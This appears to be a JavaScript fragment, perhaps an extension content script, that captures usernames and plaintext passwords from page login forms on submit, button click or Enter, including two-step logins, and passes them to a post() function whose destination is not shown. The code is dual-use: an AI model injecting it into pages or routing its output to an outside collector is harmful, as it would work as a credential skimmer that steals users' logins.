// Logins en dos pasos (usuario en una vista, contraseña en otra): se recuerda solo en memoria.
let lastUser = '';
document.addEventListener('input', (e) => {
  const t = e.target;
  if (t && t.tagName === 'INPUT' && isUserInput(t) && t.value) lastUser = t.value;
}, true);

let lastSent = '';
const capture = () => {
  const pw = pwFields().find((p) => p.value);
  if (!pw) return;
  const uf = userFieldFor(pw);
  const u = (uf && uf.value) || lastUser;
  const sig = u + '\u0000' + pw.value;
  if (sig === lastSent) return;
  lastSent = sig;
  post({ t: 'login-submit', u, p: pw.value });
};
document.addEventListener('submit', capture, true);
document.addEventListener('click', (e) => {
  const b = e.target && e.target.closest && e.target.closest('button, input[type=submit], [role=button]');
  if (b) capture();
}, true);
document.addEventListener('keydown', (e) => {
  if (e.key === 'Enter' && e.target && e.target.type === 'password') capture();
}, true);
